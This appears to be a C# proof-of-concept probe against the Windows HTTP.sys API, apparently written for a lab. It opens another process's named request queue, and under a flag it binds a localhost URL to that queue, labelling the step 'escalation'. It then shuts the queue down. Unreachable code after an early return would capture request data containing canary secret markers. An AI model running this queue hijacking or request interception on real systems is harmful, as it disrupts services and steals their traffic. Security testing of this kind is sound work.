using System.Runtime.InteropServices;
using System.Text;

internal static class RawHttp
{
    private const uint HTTP_INITIALIZE_SERVER = 1;
    private const uint OPEN_EXISTING = 1;

    [StructLayout(LayoutKind.Sequential)]
    private struct HTTPAPI_VERSION { public ushort Major; public ushort Minor; }

    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpInitialize(HTTPAPI_VERSION version, uint flags, IntPtr reserved);

    [DllImport("httpapi.dll", CharSet = CharSet.Unicode, ExactSpelling = true)]
    private static extern uint HttpCreateRequestQueue(HTTPAPI_VERSION version, string? name, IntPtr securityAttributes, uint flags, out IntPtr handle);

    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpReceiveHttpRequest(IntPtr queueHandle, uint requestId, uint flags, byte[] buffer, uint bufferLength, out uint bytesReturned, IntPtr overlapped);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpShutdownRequestQueue(IntPtr queueHandle);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpCreateServerSession(HTTPAPI_VERSION version, out ulong sessionId, uint reserved);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpCreateUrlGroup(ulong sessionId, out IntPtr urlGroup, uint reserved);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpSetUrlGroupProperty(IntPtr urlGroup, uint property, IntPtr info, uint infoLength);
    [DllImport("httpapi.dll", CharSet = CharSet.Unicode, ExactSpelling = true)]
    private static extern uint HttpAddUrlToUrlGroup(IntPtr urlGroup, string url, ulong urlContext, uint reserved);

    [StructLayout(LayoutKind.Sequential)]
    private struct HTTP_BINDING_INFO { public uint Flags; public IntPtr RequestQueueHandle; }

    private static uint TryEscalation(IntPtr queue, HTTPAPI_VERSION ver, Action<string> log)
    {
        var ss = HttpCreateServerSession(ver, out var sessionId, 0);
        log($"ESC serversession rc={ss} err={Marshal.GetLastWin32Error()} sid={sessionId}");
        if (ss != 0) return ss;
        var ug = HttpCreateUrlGroup(sessionId, out var urlGroup, 0);
        log($"ESC urlgroup rc={ug} err={Marshal.GetLastWin32Error()} handle={urlGroup}");
        if (ug != 0) return ug;
        var binding = new HTTP_BINDING_INFO { Flags = 1, RequestQueueHandle = queue };
        var bindingPtr = Marshal.AllocHGlobal(Marshal.SizeOf<HTTP_BINDING_INFO>());
        try
        {
            Marshal.StructureToPtr(binding, bindingPtr, false);
            var bp = HttpSetUrlGroupProperty(urlGroup, 7 /*HttpServerBindingProperty*/, bindingPtr, (uint)Marshal.SizeOf<HTTP_BINDING_INFO>());
            log($"ESC bind rc={bp} err={Marshal.GetLastWin32Error()}");
        }
        finally { Marshal.FreeHGlobal(bindingPtr); }
        var add = HttpAddUrlToUrlGroup(urlGroup, "http://localhost:5142/", 0, 0);
        log($"ESC addurl rc={add} err={Marshal.GetLastWin32Error()}");
        return add;
    }

    internal static void Run(Action<string> log, string queueName)
    {
        log($"WHOAMI={Environment.UserName} mode=raw");
        var ver = new HTTPAPI_VERSION { Major = 2, Minor = 0 };
        var init = HttpInitialize(ver, HTTP_INITIALIZE_SERVER, IntPtr.Zero);
        log($"HTTP_INITIALIZE rc={init} err={Marshal.GetLastWin32Error()}");
        var rcCreate = HttpCreateRequestQueue(ver, queueName, IntPtr.Zero, OPEN_EXISTING, out var queue);
        var err = Marshal.GetLastWin32Error();
        log($"HTTP_CREATE rc={rcCreate} err={err} handle={queue}");
        if (rcCreate != 0 || queue == IntPtr.Zero)
        {
            log("HTTP_CREATE_FAILED");
            return;
        }
        log("HTTP_CREATE_OK");
        if (Environment.GetEnvironmentVariable("L41_ESCALATE") == "1")
        {
            TryEscalation(queue, ver, log);
        }
        var sd0 = HttpShutdownRequestQueue(queue);
        log($"QUEUE_SHUTDOWN_IMMEDIATE rc={sd0} err={Marshal.GetLastWin32Error()}");
        return;
        var buf = new byte[65536];
        for (int i = 0; i < 40; i++)
        {
            var rc = HttpReceiveHttpRequest(queue, 0, 0, buf, (uint)buf.Length, out var bytes, IntPtr.Zero);
            if (rc == 0 && bytes > 0)
            {
                var ascii = Encoding.ASCII.GetString(buf, 0, (int)Math.Min(bytes, 4096));
                log($"RAW_RECEIVED bytes={bytes}");
                foreach (var marker in new[] { "L41SECRET", "X-L41-CANARY", "GET " })
                {
                    var idx = ascii.IndexOf(marker, StringComparison.Ordinal);
                    if (idx >= 0)
                    {
                        var seg = ascii.Substring(idx, Math.Min(160, ascii.Length - idx)).Replace('\r', ' ').Replace('\n', ' ');
                        log($"CAPTURED_MARKER {marker} :: {seg}");
                    }
                }
                var sd = HttpShutdownRequestQueue(queue);
                log($"QUEUE_SHUTDOWN rc={sd} err={Marshal.GetLastWin32Error()}");
                log("RAW_DONE");
                return;
            }
            log($"RAW_RECEIVE rc={rc} err={Marshal.GetLastWin32Error()}");
            Thread.Sleep(200);
        }
        log("RAW_TIMEOUT");
    }
}
